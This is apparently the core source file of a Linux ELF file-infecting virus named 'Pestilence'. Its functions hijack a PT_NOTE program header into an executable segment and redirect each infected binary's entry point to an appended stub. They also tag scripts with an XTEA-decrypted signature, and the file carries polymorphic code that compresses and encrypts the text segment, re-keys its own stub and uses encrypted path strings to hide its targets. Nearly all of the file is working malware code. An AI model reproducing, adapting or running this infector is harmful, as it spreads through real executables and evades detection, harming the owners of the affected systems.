#include <ft_pestilence.h>
#include "stub_code64.h"
#include "stub_code32.h"
#include "stub_codePOLY.h"
/* ------------------------------------------------------------------------- */
/* Class-specific stages: they read/write the real Elf32 / Elf64 structs     */
/* from binary->buffer (or p->target_file) and store results in the shared   */
/*  t_pestilence.                                                                */
/* These are the only functions that must exist in a 32- and a 64-bit form.  */
/* ------------------------------------------------------------------------- */
// Locate the executable segment and record its location/size (always needed:
// even in the plain fallback the stub's mprotect targets it). Then decide if it
// can be compressed and cut target_file: not if it starts at file offset 0 (it holds the
// ELF header), nor if another segment sits in the PAGE-aligned cut span. On
// success p->compress = true and p->blob holds the compressed bytes; otherwise
// p->compress = false, blob = NULL, cut_size = 0 (plain injection fallback).
// Returns false only on a real error (no exec segment, allocation failure).
static bool compress_text64(t_pestilence *p)
{
    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)p->binary->buffer;
    Elf64_Phdr *phdr = (Elf64_Phdr *)(p->binary->buffer + ehdr->e_phoff);
    bool        found = false;

    for(int i = 0; i < ehdr->e_phnum; i++)
        if(phdr[i].p_type == PT_LOAD && (phdr[i].p_flags & PF_X))
        {
            p->seg_idx    = i;
            p->seg_vaddr  = phdr[i].p_vaddr;
            p->seg_offset = phdr[i].p_offset;
            p->origin_len = phdr[i].p_filesz;
            found = true;
            break;
        }
    if(!found)
    {
        return false;
    }
    p->cut_size = (p->origin_len + PAGE - 1) & ~(PAGE - 1);
    // Decide whether the exec segment can be cut target_file safely.
    p->compress = true;
    if(p->seg_offset == 0)                  // cutting would hit the ELF header
        p->compress = false;
    else
        for(int i = 0; i < ehdr->e_phnum; i++)
        {
            if(i == p->seg_idx)
                continue;
            if(phdr[i].p_offset >= p->seg_offset && phdr[i].p_offset < p->seg_offset + p->cut_size)
            {
                p->compress = false;        // another segment sits in the cut span
                break;
            }
        }
    if(p->compress)
    {
        p->blob = compress_rle(p->binary->buffer + p->seg_offset, p->origin_len, &p->blob_size);
        if(!p->blob)
        {
            return false;
        }
    }
    else
    {
        p->blob      = NULL;
        p->blob_size = 0;
        p->cut_size  = 0;                    // no cut: plain injection fallback
    }
    return true;
}

// Redirect the entry point to the stub and turn the hijacked PT_NOTE into the
// stub's PT_LOAD.
static void patch_elf64(t_pestilence *p)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->target_file;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->target_file + eh->e_phoff);

    eh->e_entry    = p->payload_va;

    Elf64_Phdr *ptnote = &ph[p->ptnote_pos];
    ptnote->p_type   = PT_LOAD;
    ptnote->p_offset = p->payload_offset;
    ptnote->p_vaddr  = p->payload_va;
    ptnote->p_paddr  = p->payload_va;
    ptnote->p_filesz = p->payload_size;
    ptnote->p_memsz  = p->payload_size;
    ptnote->p_flags  = PF_R | PF_W | PF_X;
    ptnote->p_align  = PAGE;
}

static void patch_elf32(t_pestilence *p)
{
    Elf32_Ehdr *eh = (Elf32_Ehdr *)p->target_file;
    Elf32_Phdr *ph = (Elf32_Phdr *)(p->target_file + eh->e_phoff);

    eh->e_entry    = p->payload_va;

    Elf32_Phdr *ptnote = &ph[p->ptnote_pos];
    ptnote->p_type   = PT_LOAD;
    ptnote->p_offset = p->payload_offset;
    ptnote->p_vaddr  = p->payload_va;
    ptnote->p_paddr  = p->payload_va;
    ptnote->p_filesz = p->payload_size;
    ptnote->p_memsz  = p->payload_size;
    ptnote->p_flags  = PF_R | PF_W | PF_X;
    ptnote->p_align  = PAGE;
}

static void patch_poly(t_pestilence *p)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->target_file;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->target_file + eh->e_phoff);

    for(int i = 0; i < eh->e_phnum; i++)
    {
        if(i == p->ptnote_pos)
            continue;
        if(ph[i].p_offset > p->seg_offset)
            ph[i].p_offset -= p->cut_size;
    }
    if(p->compress)
        ph[p->seg_idx].p_filesz = 0;
    eh->e_shoff    = 0;
    eh->e_shnum    = 0;
    eh->e_shstrndx = 0;
    eh->e_entry    = p->payload_va;

    Elf64_Phdr *ptnote = &ph[p->ptnote_pos];
    ptnote->p_type   = PT_LOAD;
    ptnote->p_offset = p->payload_offset;
    ptnote->p_vaddr  = p->payload_va;
    ptnote->p_paddr  = p->payload_va;
    ptnote->p_filesz = p->payload_size;
    ptnote->p_memsz  = p->payload_size;
    ptnote->p_flags  = PF_R | PF_W | PF_X;
    ptnote->p_align  = PAGE;
}

/* ------------------------------------------------------------------------- */
/* Class-independent stages: they only touch scalars and raw bytes, so a     */
/* single version serves both ELF32 and ELF64.                               */
/* ------------------------------------------------------------------------- */

static bool patch_sign(t_pestilence *p)
{
    size_t         region = sizeof(PESTILENCE);
    unsigned char *needle = memmem(p->target_file, p->target_size, PESTILENCE, region);
    if (!needle)
        return false;
    size_t nmots = region / sizeof(uint32_t);
    char  *str   = decrypt_xtea(nmots, PESTILENCE);
    if (!str)
        return false;
    size_t n = strnlen(str, region);
    memcpy(needle, str, n);
    if (n < region)
        memset(needle + n, 0, region - n);
    memset(str, 0, strlen(str));
    free(str);
    return true;
}

// Build the output image: copy the original binary unchanged, then append the
// stub at the PAGE-aligned end of the image.
static bool assemble_output(t_pestilence *p)
{
    size_t image_size = (size_t)p->binary->file_size;

    p->payload_offset = (image_size + PAGE - 1) & ~(PAGE - 1);
    p->target_size    = p->payload_offset + p->payload_size;
    p->target_file    = ft_calloc(1, p->target_size);
    if(!p->target_file)
    {
        return false;
    }
    // Original image, unchanged
    ft_memcpy(p->target_file, p->binary->buffer, image_size);
    // Stub at the PAGE-aligned end
    ft_memcpy(p->target_file + p->payload_offset, p->payload, p->payload_size);
    return true;
}

static bool assemble_output_poly(t_pestilence *p)
{
    // Bytes kept after the cut. If the exec segment is the last content in the
    // file, seg_offset + cut_size may exceed file_size: there is then no tail.
    size_t tail_off     = p->seg_offset + p->cut_size;
    size_t tail_len     = ((size_t)p->binary->file_size > tail_off) ? (size_t)p->binary->file_size - tail_off : 0;
    size_t reduced_size = p->seg_offset + tail_len;

    p->payload_offset   = (reduced_size + PAGE - 1) & ~(PAGE - 1);
    p->target_size         = p->payload_offset + p->payload_size;
    p->target_file              = ft_calloc(1, p->target_size);
    if(!p->target_file)
    {
        return false;
    }
    // Head : [0, seg_offset)
    ft_memcpy(p->target_file, p->binary->buffer, p->seg_offset);
    // Shifted queue : [seg_offset + cut_size, file_size) written at seg_offset
    if(tail_len)
        ft_memcpy(p->target_file + p->seg_offset, p->binary->buffer + tail_off, tail_len);
    // Stub + blob at the reduced, PAGE-aligned end
    ft_memcpy(p->target_file + p->payload_offset, p->payload, p->payload_size);
    return true;
}

// Write the new binary in one shot
static bool write_output(uint8_t* target_file, size_t target_size, const char *path)
{
    long fd = syscall(SYS_openat, AT_FDCWD, path, O_WRONLY | O_TRUNC | O_CREAT, 0755);
    if(fd == -1)
    {
        return false;
    }
    if(syscall(SYS_write, fd, target_file, target_size) != (ssize_t)target_size)
    {
        syscall(SYS_close, fd);
        return false;
    }
    syscall(SYS_close, fd);
    return true;
}

static bool get_marker_offset(const unsigned char *buffer, const size_t limit, const uint32_t marker, size_t *offset)
{
    bool found = false;
    for(size_t k = 0; k + 4 <= limit; k++)
    {
        if(*(uint32_t *)(buffer + k) == marker)
        {
            *offset = k;
            found = true;
            break ;
        }
    }
    return found;
}

static bool get_marker16_offset(const unsigned char *buffer, const size_t limit, const uint32_t marker, size_t *offset)
{
    bool found = false;
    for(size_t k = 0; k + 16 <= limit; k++)
    {
        bool match = true;
        for(int i = 0; i < 4; i++)
        {
            if(*(uint32_t *)(buffer + k + 4 * i) != marker)
            {
                match = false;
                break;
            }
        }
        if(match)
        {
            *offset = k;
            found = true;
            break;
        }
    }
    return found;
}

static t_derived_key *recover_key(t_pestilence *p)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->binary->buffer;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->binary->buffer + eh->e_phoff);

    off_t stub_off = -1;
    for (int i = 0; i < eh->e_phnum; i++) {
        if (ph[i].p_type == PT_LOAD && ph[i].p_vaddr == eh->e_entry) {
            stub_off = ph[i].p_offset;
            break;
        }
    }
    if (stub_off < 0)
        return NULL;

    size_t key_off;
    size_t iv_off;
    if (!get_marker16_offset(stub_codePOLY, stub_code_lenPOLY, KEY_MKR, &key_off))
        return NULL;
    if (!get_marker16_offset(stub_codePOLY, stub_code_lenPOLY, IV_MKR,  &iv_off))
        return NULL;

    t_derived_key *DK = malloc(sizeof(*DK));
    if (!DK)
        return NULL;
    DK->key = malloc(16);
    DK->iv  = malloc(16);
    if (!DK->key || !DK->iv)
    {
        free(DK->key);
        free(DK->iv);
        free(DK);
        return NULL;
    }
    ft_memcpy(DK->key, p->binary->buffer + stub_off + key_off, 16);
    ft_memcpy(DK->iv,  p->binary->buffer + stub_off + iv_off,  16);

    return DK;
}

static t_derived_key *patch_key(t_pestilence *p)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->binary->buffer;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->binary->buffer + eh->e_phoff);

    off_t stub_off = -1;
    for (int i = 0; i < eh->e_phnum; i++) {
        if (ph[i].p_type == PT_LOAD && ph[i].p_vaddr == eh->e_entry) {
            stub_off = ph[i].p_offset;
            break;
        }
    }
    if (stub_off < 0)
        return NULL;

    size_t key_off;
    size_t iv_off;
    if (!get_marker16_offset(stub_codePOLY, stub_code_lenPOLY, KEY_MKR, &key_off))
        return NULL;
    if (!get_marker16_offset(stub_codePOLY, stub_code_lenPOLY, IV_MKR,  &iv_off))
        return NULL;
    t_derived_key* DK = malloc(sizeof(t_derived_key));
    *DK = genkey();
    ft_memcpy(p->binary->buffer + stub_off + key_off, DK->key, 16);
    ft_memcpy(p->binary->buffer + stub_off + iv_off, DK->iv, 16);

    return DK;
}

static size_t recover_marker(t_pestilence *p, const uint32_t marker)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)p->binary->buffer;
    Elf64_Phdr *ph = (Elf64_Phdr *)(p->binary->buffer + eh->e_phoff);

    off_t stub_off = -1;
    for (int i = 0; i < eh->e_phnum; i++) {
        if (ph[i].p_type == PT_LOAD && ph[i].p_vaddr == eh->e_entry) {
            stub_off = ph[i].p_offset;
            break;
        }
    }
    if (stub_off < 0)
        return (size_t)-1;

    size_t marker_off;
    if (!get_marker_offset(stub_codePOLY, stub_code_lenPOLY, marker, &marker_off))
        return (size_t)-1;

    uint32_t v;
    ft_memcpy(&v, p->binary->buffer + stub_off + marker_off, sizeof v);
    return v;
}
/* ------------------------------------------------------------------------- */
/* Pipelines                                                                 */
/* ------------------------------------------------------------------------- */

// Pipeline: hijack a PT_NOTE, drop the stub past the image, redirect the entry.
int infects_64(t_binary *binary, char *full_path)
{
    t_pestilence p = {0};
    p.binary = binary;
    if(!elf64_parser(&p))
        return free_packer(&p, 1);
    if(!build_stub(&p, stub_code64, stub_code_len64))
        return free_packer(&p, 1);
    if(!assemble_output(&p))
        return free_packer(&p, 1);
    patch_elf64(&p);
    if(!patch_sign(&p))
        return free_packer(&p, 1);
    if(!write_output(p.target_file, p.target_size, full_path))
        return free_packer(&p, 1);
    return free_packer(&p, 0);
}

int infects_32(t_binary *binary, char *full_path)
{
    t_pestilence p = {0};
    p.binary = binary;
    if(!elf32_parser(&p))
        return free_packer(&p, 1);
    if(!build_stub(&p, stub_code32, stub_code_len32))
        return free_packer(&p, 1);
    if(!assemble_output(&p))
        return free_packer(&p, 1);
    patch_elf32(&p);
    if(!patch_sign(&p))
        return free_packer(&p, 1);
    if(!write_output(p.target_file, p.target_size, full_path))
        return free_packer(&p, 1);
    return free_packer(&p, 0);
}

int infects_script(t_binary *binary, char *full_path)
{
    size_t len      = sizeof(PESTILENCE) / sizeof(uint32_t);
    t_pestilence p  = {0};
    p.binary        = binary;
    p.target_size   = p.binary->file_size + len + 2;
    p.target_file   = ft_calloc(1, p.target_size);
    
    if(!p.target_file)
        return(free_packer(&p, 1));
    ft_memcpy(p.target_file, p.binary->buffer, p.binary->file_size);
    ft_memcpy(p.target_file + p.binary->file_size, "\n#", 2);
    char *str = decrypt_xtea(len, PESTILENCE);
    if(!str)
        return free_packer(&p, 1);
    ft_memcpy(p.target_file + p.binary->file_size + 2, str, len);
    memset(str, 0, strlen(str));
    free(str);
    if(!write_output(p.target_file, p.target_size, full_path))
        return free_packer(&p, 1);
    return free_packer(&p, 0);
}

int polymorphy(void)
{
    uint32_t file[4] = {0xe527ee17, 0x99959303, 0x3b66f1ac, 0xdae79039};
    uint32_t temp[4] = {0xe527ee17, 0x99959303, 0x5417848c, 0xcea6f0f5};

    t_binary *binary = ft_calloc(1, sizeof(t_binary));
    if(!binary)
        return 1;
    char *bin = decrypt_xtea(sizeof(file) / sizeof(uint32_t), file);
    if(!bin)
        return 1;
    open_binary_in_memory(bin, binary);
    memset(bin, 0, strlen(bin));
    free(bin);
    if(!binary->buffer)
        return 1;

    t_pestilence p = {0};
    p.binary = binary;
    if(!elf64_parser(&p))
    {
        free_binary(binary);
        return free_packer(&p, 1);
    }

    t_derived_key* DK = recover_key(&p);
    uint8_t* target;
    size_t target_size;
    uint8_t* target_file;
    size_t target_file_size;
    if (DK != NULL)
    {
        size_t blob_off = recover_marker(&p, STUB_CODE_LEN_MKR);
        size_t blob_size = recover_marker(&p, BLOB_SIZE_MKR);
        syscall(SYS_mprotect, binary->buffer, binary->file_size, PROT_READ | PROT_WRITE);
        decrypt(p.binary->buffer + p.entry_off + blob_off, blob_size, DK->key, DK->iv);
        target = p.binary->buffer + p.entry_off + blob_off;
        target_size = blob_size;
        free(DK->key);
        free(DK->iv);
        free(DK);
        DK = patch_key(&p);
        encrypt(target, target_size, DK->key, DK->iv);
        free(DK->key);
        free(DK->iv);
        free(DK);
        target_file = p.binary->buffer;
        target_file_size = p.binary->file_size;
    }
    else
    {
        if(!compress_text64(&p))
            return free_packer(&p, 1);
        target = p.blob;
        target_size = p.blob_size;
        p.DK = genkey();
        if(p.DK.key == NULL || p.DK.iv == NULL)
        {
            free_binary(binary);
            return free_packer(&p, 1);
        }
        syscall(SYS_mprotect, binary->buffer, binary->file_size, PROT_READ | PROT_WRITE);
        encrypt(p.blob, p.blob_size, p.DK.key, p.DK.iv);
        if(!build_stub_poly(&p, stub_codePOLY, stub_code_lenPOLY))
        {
            free_binary(binary);
            return free_packer(&p, 1);
        }
        if(!assemble_output_poly(&p))
        {
            free_binary(binary);
            return free_packer(&p, 1);
        }
        patch_poly(&p);
        target_file = p.target_file;
        target_file_size = p.target_size;
        
    }
    char *bin2 = decrypt_xtea(sizeof(temp) / sizeof(uint32_t), temp);
    if(!bin2)
    {
        free_binary(binary);
        return free_packer(&p, 1);
    }
    if(!write_output(target_file, target_file_size, bin2))
    {
        free_binary(binary);
        return free_packer(&p, 1);
    }
    bin = decrypt_xtea(sizeof(file) / sizeof(uint32_t), file);
    if(!bin)
    {
        free_binary(binary);
        return free_packer(&p, 1);
    }
    syscall(SYS_renameat, AT_FDCWD, bin2, AT_FDCWD, bin);
    memset(bin, 0, strlen(bin));
    free(bin);
    memset(bin2, 0, strlen(bin2));
    free(bin2);
    free_binary(binary);
    return free_packer(&p, 0);
}